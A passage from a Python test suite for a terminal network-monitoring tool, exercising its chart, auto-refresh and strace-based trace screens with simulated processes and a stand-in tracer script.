            assert screen.mode == "out" and "total 50.8K" in screen.legend().plain      # 52000 B out
            await pilot.press("b")
            await pilot.pause()
            assert screen.mode == "both"

            # Left/right and the number keys change the time range
            await pilot.press("left", "left", "left")
            await pilot.pause()
            assert RANGE_LABELS[screen.range_index] == "1m"
            await pilot.press("8")
            await pilot.pause()
            assert RANGE_LABELS[screen.range_index] == "4w"
            await pilot.press("right")
            await pilot.pause()
            assert RANGE_LABELS[screen.range_index] == "4w" and "total 878.9K" in screen.legend().plain
            await pilot.press("escape")
            await pilot.pause()
            assert not isinstance(app.screen, ChartScreen)

            # p: only the process of the selected row
            await pilot.press("down", "p")
            await pilot.pause(0.3)
            screen = app.screen
            assert isinstance(screen, ChartScreen) and screen.key == (20, "ssh")
            assert "ssh (PID 20)" in screen.query_one("#chart_title").render().plain
            assert "total 2.0K" in screen.legend().plain.split("\n")[1]                # 2000 B out
            await pilot.press("p")
            await pilot.pause()
            assert not isinstance(app.screen, ChartScreen)
    run(scenario())


def test_auto_refresh_interval():
    async def scenario():
        app, collector, _ = make_app([FIREFOX], poll_interval="auto")
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot, 1)
            assert app.auto_interval and "Refresh: auto" in app.status_display.text
            collector.specs = [FIREFOX, SSH]             # activity: fastest interval
            await settle(pilot, 1)
            assert app.refresh_interval == 0.25
            await settle(pilot, 3)                       # quiet: backs off
            assert 0.25 < app.refresh_interval <= 2.0
            slower = app.refresh_interval
            await pilot.press("c")                       # watching a chart keeps it fast
            await pilot.pause()
            await settle(pilot, 1)
            assert app.refresh_interval == 0.25 < slower
            await pilot.press("escape")
            await pilot.pause()

            await pilot.press("-")                       # a manual step ends the automatic mode
            await pilot.pause()
            assert not app.auto_interval and app.refresh_interval == 0.5
            assert "auto" not in app.status_display.text
            await pilot.press("A")
            await pilot.pause()
            assert app.auto_interval
            await pilot.press("A")
            await pilot.pause()
            assert not app.auto_interval
    run(scenario())


def test_trace_screen(tmp_path):
    import os
    import sys
    from wtfcalls.tui import TraceScreen

    # Stands in for strace: prints what it was asked for and a few calls, then keeps running
    script = tmp_path / "fake_strace.py"
    script.write_text(
        "import sys, time\n"
        "category = sys.argv[1]\n"
        "print('12:00:00.000001 connect(3<TCP:[10.0.0.2:5000]>, {}, 16) = 0 <' + category + '>',"
        " file=sys.stderr, flush=True)\n"
        "print('12:00:00.000002 openat(AT_FDCWD, \"/nope\", O_RDONLY) = -1 ENOENT',"
        " file=sys.stderr, flush=True)\n"
        "if category == 'process':\n"
        "    print('strace: attach: ptrace(PTRACE_SEIZE, 1): Operation not permitted',"
        " file=sys.stderr, flush=True)\n"
        "    sys.exit(1)\n"
        "time.sleep(60)\n")
    asked = []

    def fake_command(pid, category):
        asked.append((pid, category))
        return [sys.executable, str(script), category]

    async def wait_for(pilot, condition):
        for _ in range(100):
            if condition():
                return
            await pilot.pause(0.05)
        raise AssertionError("timed out: " + app_text(pilot.app))

    def app_text(app):
        return "\n".join(strip.text for strip in app.screen.query_one("#trace_log").lines)

    async def scenario():
        specs = [dict(pid=os.getpid(), name="aaa-me", lp=50001, rp=443),
                 dict(pid=0, name="<Unknown>", lp=50002, rp=443)]
        app, _, _ = make_app(specs)
        app.trace_command = fake_command
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            await pilot.press("T")                       # row without PID
            await pilot.pause()
            assert not isinstance(app.screen, TraceScreen)
            assert "owning process is unknown" in app.status_display.text

            await pilot.press("down", "T")
            await pilot.pause()
            screen = app.screen
            assert isinstance(screen, TraceScreen)
            await wait_for(pilot, lambda: "<network>" in app_text(app))
            assert "connect(3<TCP:[10.0.0.2:5000]>" in app_text(app) and "= -1 ENOENT" in app_text(app)
            assert f"(PID {os.getpid()})" in screen.title_text and "Network" in screen.title_text
            assert "running" in screen.title_text and "2 lines" in screen.title_text
            first = screen._process
            assert first.returncode is None

            # f switches to file calls: the old tracer is stopped, a new one started
            await pilot.press("f")
            await wait_for(pilot, lambda: "<file>" in app_text(app))
            assert asked[-1] == (os.getpid(), "file") and "Files" in screen.title_text
            await wait_for(pilot, lambda: first.returncode is not None)

            # Space holds the display, c clears it
            await pilot.press("space")
            await pilot.pause()
            assert "PAUSED" in screen.title_text
            await pilot.press("space", "c")
            await pilot.pause(0.3)
            assert app_text(app).strip() == "" and "0 lines" in screen.title_text

            # A tracer that is not allowed to attach: its message plus what to do about it
            await pilot.press("p")
            await wait_for(pilot, lambda: "ended (exit code 1)" in screen.title_text)
            await wait_for(pilot, lambda: "run wtfcalls as root" in app_text(app))

            # Closing stops the tracer
            await pilot.press("a")
            await wait_for(pilot, lambda: "<all>" in app_text(app))
            last = screen._process
            await pilot.press("escape")
            await pilot.pause()
            assert not isinstance(app.screen, TraceScreen)
            await wait_for_exit(last)
    run(scenario())


async def wait_for_exit(process):
    await asyncio.wait_for(process.wait(), 5)
